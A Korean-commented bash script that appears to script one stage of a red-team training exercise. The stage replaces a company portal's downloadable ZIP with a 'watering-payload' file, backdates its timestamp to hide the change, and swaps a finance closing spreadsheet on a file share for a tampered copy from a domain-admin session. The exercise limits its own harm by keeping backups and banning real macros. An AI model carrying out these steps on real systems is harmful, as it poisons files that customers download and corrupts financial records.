#!/bin/bash
# ============================================================
# 4단계 — 포털 다운로드 파일 교체 (A4-01 ~ A4-03)
# ============================================================
# ※ 이 명령은 웹 EC2 리버스셸(1단계 셸)에서 실행한다.
#    Kali에서 직접 실행하지 않음.
# ============================================================

cat <<'COMMANDS'
# ──────────────────────────────────────────────
# 웹 EC2 셸에서 실행 (skylogis@10.30.20.10)
# ──────────────────────────────────────────────

DOWNLOADS="/var/www/skylogis/downloads"
TARGET="skylogis_waybill_form.zip"

# A4-01: 원본 확인 + 해시 기록
echo "--- 원본 상태 ---"
ls -la "$DOWNLOADS/$TARGET"
sha256sum "$DOWNLOADS/$TARGET"

# A4-02: 모사 ZIP으로 교체
# (사전에 Kali에서 ZIP을 웹 EC2로 전송해야 함)
# 방법: base64 인코딩 또는 C2 터널 경유 HTTP
cp "$DOWNLOADS/$TARGET" "$DOWNLOADS/${TARGET}.bak"   # 원본 백업
cp /tmp/watering-payload.zip "$DOWNLOADS/$TARGET"
echo ""
echo "--- 교체 후 ---"
sha256sum "$DOWNLOADS/$TARGET"

# A4-03: (선택) mtime 조작 — ctime은 바뀜 → 분석 포인트
touch -r "$DOWNLOADS/${TARGET}.bak" "$DOWNLOADS/$TARGET"
stat "$DOWNLOADS/$TARGET"

# ──────────────────────────────────────────────
# 거래처 역할 단말에서 다운로드 (A4-04)
# 구건호가 핫스팟 IP로 2~3회 접속하여 다운로드
# ──────────────────────────────────────────────

COMMANDS

echo ""
echo "── 결산 파일 오염 (A4-05) ──"
cat <<'COMMANDS'
# ──────────────────────────────────────────────
# SKY-FS01 DA 세션에서 실행 (3단계 PtH 결과, D-53)
# ──────────────────────────────────────────────

$FINANCE = "\\SKY-FS01\Finance"
$TARGET  = "모기업_결산_202612.xlsx"

# 원본 해시 기록
Get-FileHash "$FINANCE\$TARGET" -Algorithm SHA256

# 오염본으로 교체 (실제 매크로 금지 — "오염 표식" 시트 추가한 사본)
Copy-Item "$FINANCE\$TARGET" "$FINANCE\${TARGET}.bak"
Copy-Item "C:\Users\Public\tampered_closing.xlsx" "$FINANCE\$TARGET"

# 교체 후 해시
Get-FileHash "$FINANCE\$TARGET" -Algorithm SHA256

COMMANDS
